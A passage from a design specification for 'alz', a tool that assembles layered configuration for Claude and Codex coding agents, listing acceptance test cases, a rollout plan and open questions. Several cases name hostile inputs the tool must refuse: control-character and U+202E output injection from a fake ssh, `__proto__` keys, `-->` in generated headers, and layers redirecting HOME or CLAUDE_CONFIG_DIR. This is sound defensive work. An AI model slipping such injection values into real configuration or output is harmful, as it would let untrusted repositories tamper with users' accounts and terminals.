23. **Account folders by name only** (TASK-50.4, TASK-50.5): a dry run of
    `alz account init <name>` changes nothing. A real run without `--share` creates only the
    `0700` account folders and makes no link. Each `--share` item that exists in the default
    folder is linked, with a warning, and a whole item it replaces is backed up by renaming;
    `--share skills` gives Claude a real `skills/` folder with one link per entry, without
    `synced` or `.trash`, and leaves an entry that already exists alone. It refuses `default`,
    `alz-blocked`, the configured `default_name`, a symlinked account folder or parent, and a
    `--share` item that §7.13 does not list (before planning), and a rerun with the same
    arguments changes nothing. `alz doctor` reports no item as not linked, does not count the
    blocked folders as accounts and warns when one exists. Neither command opens a file inside
    an account folder.
24. **Untrusted repository**, account cases (TASK-50.8): a repo layer (whatever its `kind`), a group
    layer, a public `client` layer, a second `client` layer, or a `client` layer reached
    through a link inside the repository that declares `account` fails the build and names
    the layers, and `alz init` prints it as a warning. A layer that sets `CLAUDE_CONFIG_DIR`,
    `CODEX_HOME`, `HOME`, `XDG_CONFIG_HOME`, `XDG_STATE_HOME` or `XDG_CACHE_HOME` through
    `settings.yaml` (Claude `env`, or a Codex `shell_environment_policy` whose `set` names one,
    whose `exclude` matches one or whose `filters` entry not set to `include` matches one,
    also under a profile; or a key such as `NAME=x` that is not a plain variable name), an MCP `env_from`, an agent's native `mcpServers`, or a passthrough
    settings, `.mcp.json`, plugin manifest, agent or `.toml` file (at any depth, whatever its
    target) fails
    the build and names the layer, as does a passthrough path with a non-ASCII character; a Codex policy that only changes
    `include_only` or `inherit`, or excludes other names, still builds. `alz account which` ignores a refused declaration with one
    warning, whatever the number of targets, and the client's allowed account still applies;
    the resolver that `alz run` and the hook will use reports it once (TASK-50.10). A
    declaration made by the repository's own layer is refused by `alz account allow`, an
    external client layer's source is shown quoted before the prompt, and a hub directory whose
    name holds ESC prints no control character (TASK-50.11).
25. **Name order** (TASK-64): instruction files `z.md`,
    `｡.md` (U+FF61) and `😀.md` (U+1F600) give `AGENTS.md` blocks in that order; the
    layer's content hash in `layer.lock` lists its files in that order (§5.3); `.claude/settings.json`
    keys `-x`, `10`, `9`, `a`, `｡`, `😀` appear in that order; `alz check` then passes.
26. **YAML limits** (TASK-59, TASK-60, TASK-62),
    through `alz lint --layer`:
    - a `layer.yaml` at each limit of §7.13 "YAML limits" lints;
    - one past a limit is the error `yaml`: 1 MiB + 1 byte, 101 aliases, 65 levels, 20001 nodes,
      10001 replayed events;
    - so are invalid UTF-8, two documents, a cyclic alias, an unresolved alias, whose name never
      reaches the output, and an escape that decodes to a control character;
    - `!foo` and `!!binary` are the error `yaml-tag`;
    - a file with CRLF line ends lints.
27. **Layer and manifest schema** (TASK-61):
    - `alz lint` in a repository refuses `ref: [x]` and `ref: 1.10` with `manifest`, naming
      `stack[<n>].ref` and printing neither value, and gets past `ref: "1.10"`;
    - `alz lint --layer` refuses `version: 1.10` with `layer`, naming `version`.
28. **Sources and the layer cache through `alz lint`** (TASK-55.4; TASK-52, TASK-53, TASK-63,
    TASK-68, TASK-69, TASK-71).
    - The cases about sources and the cache get the same verdicts through `alz lint` as through
      `alz build`.
    - With `XDG_CACHE_HOME` empty or relative, the cache is `~/.cache/agent-layerz` under the
      fake home, and the repository tree is unchanged.
    - A `path:` layer at the fake home, or reached through a link into `~/.claude-x`, is refused
      before anything in it is opened, and so is a cache root inside an account folder.
    - Run as a pre-commit hook in a main checkout and in a linked worktree, `alz lint` leaves
      the index and the repository byte-identical.
    - A failed fetch prints `cannot fetch '<source>': <line>` in full. A fake `ssh` that writes
      ESC, CR and U+202E leaves none of them in the output.
    - A layer holding a name with the byte 0xFF is the error `layer`, on Linux only.
    - A `git:` source with credentials is the error `source`, and the token appears nowhere.
    - Each of these holds for `alz build` as well, and the pre-commit hook case for `alz check`
      (TASK-52, TASK-53, TASK-63, TASK-69).
29. **Settings and MCP keys** (TASK-55.5, TASK-106): a
    settings or MCP file whose top-level key is not accepted is refused, whatever the key.
    For `settings.yaml` the accepted keys are target ids (§5.2 **Target ids**, §7.9), so `claude`,
    `codex` and `antigravity` are accepted and `__proto__` and `Claude` are not; for `mcp.yaml` the
    keys are server ids (§7.7). Through `alz lint --layer` the refusal is an error naming the file; through
    `alz build` it also writes no output.
30. **The writer and generated headers** (TASK-55.6): each rule of §4.3 holds for `alz build`
    and, where it reports, for `alz check`. A file that `layer.lock` lists but whose bytes no
    longer match and that has no mark is never overwritten or deleted. A path under a link, and a
    path that is not a regular file, is a collision, and nothing is written through the link. A
    passthrough `.claude/Settings.json` collides with the generated `.claude/settings.json`. A file
    a layer ships at `Backlog/x.md` is left out as protected. A layer file name with a line feed, a
    C1 control or a format character is the error `layer`. A header source holding such a character
    or `-->`, through a layer version, a ref or a path, is the error `layer`. `É` and `é` fold to
    one path, and `?` in `protected_paths` matches a character above U+FFFF. `--adopt` refuses text the layer reader would refuse, keeps the comments and
    every other byte of `layer.yaml`, and writes nothing when one file cannot be adopted.
31. **Golden output** (TASK-55.6): for every fixture repository, the files `alz build` writes and
    `layer.lock` are byte-identical to the golden trees committed for it. The layer files
    `alz build --adopt` writes follow §10.2, also where a rule quotes or escapes text (TASK-73).
32. **Commit identity and accounts** (TASK-55.7): every line that the commit identity step,
    `alz account which` and `alz account allow` print is stated in §9.4, §10.1 and §10.3.
    `alz account allow`, its prompt, Ctrl-C at the prompt and the account note behave on a
    terminal as §7.13 says. `alz account which` resolves the working directory once on every
    platform; the identity step's git calls get none of the variables §9.4 removes; a link at
    `.git` or `.git/config` found before a write stops it and one found after it is reported;
    and with `HOME` unset and no user database entry, resolution fails closed (TASK-72).
33. **Each person's own identity** (§7.12, TASK-151.3): a first layer outside the
    repository declares a named identity (reserved domains only) and a later layer declares
    `each-person`: a private `kind: client` layer outside the repository in one stack, the repo
    layer in another. The build succeeds; the Commits section is the `each-person` text naming
    that later layer, and the header names its `layer.yaml`; no generated file holds the named
    identity's name or email, `GIT_AUTHOR_IDENT` or `do not commit`. In a fresh git repository
    whose global config holds another identity, `alz init` and `alz build --adopt` leave
    `.git/config` without `user.name` and `user.email`, start no git command for the identity
    and print no `identity` line, and `alz check` without `--skip-identity` passes.
    `each-person` in a group layer and in a public layer builds alike, and a named identity
    that a layer may not declare is still a build error next to it. `Each-Person`, `true`, a
    number and a list are the error `layer` naming `commit_identity` without the value. A stack
    that declares only named identities, or none, builds byte-identical output to before
    (the golden trees of §13.31 are unchanged).
34. **Line ends** (TASK-151.2): a `core.autocrlf=true` clone of a built repository holds no carriage
    return and passes `alz check`, and a `git:` layer fetched under `core.autocrlf=true`, under
    `core.eol=crlf` with an in-tree `* text=auto`, or under a global attributes file with
    `* text eol=crlf` gives the same cache entry and the same `layer.lock` as one fetched
    without them.

---

## 14. Rollout (generic, for any client)

1. **Personal layer:** extract universal standards, generic agent personas (architect,
   designer, domain-expert, backend-engineer, frontend-engineer, reviewer, …), generic
   skills, security-floor hooks and denies, and model aliases. Declare your
   `commit_identity` (§7.12). Mark it `public` and run `lint`.
2. **Client hub + layer:** for each client, create the private hub repo at `<client-root>/hub/`
   (§4.4). Put the domain context, constraints, persona overlays and client-wide slot fills
   in `hub/layer/` (`kind: client`, private), plus a `commit_identity` if the client issues
   you an email, and tag it `layer-v0.1.0`. Put the docs, specs and Backlog.md board in the
   rest of the hub. If several people commit in the client's repositories, declare
   `commit_identity: each-person` there instead; a single repository that several people
   commit in declares it in its repo layer (§7.12).
3. **Repo layer:** in each repo, run `alz init`, add the stack-specific slot fills
   (`stack-conventions`, …), set the MCP allowlist and budgets, then `alz build`.
4. **Clean the account dirs:** move agents and skills out of `~/.claude*` and `~/.codex*`
   into the right layer until `alz doctor` is clean.
5. **CI:** add `alz check --skip-identity` to each repo's pipeline (a CI runner has no owner
   identity; with `each-person` the flag changes nothing), and plain `alz check` to the
   agent's Stop hook if wanted.
6. **Iterate:** each lesson learned (e.g. from a `/learn` command) goes into the narrowest
   layer it applies to, as a PR on that layer's repo, followed by `alz update` in consumers.

---

## 15. Open questions (decide before v1.0)

- Should `group` layers be first-class (e.g. auto-detected from a folder convention), or
  only declared explicitly in each repo's stack? Leaning towards explicit.
- Should `commit_generated` default to `true` for every client, or be configurable per
  client layer? Leaning towards a client-layer default that repos can override.
- Format for publishing a layer as a native Claude/Codex plugin (§11): later.
- A third target (Gemini CLI / OpenCode) once v1 is stable.
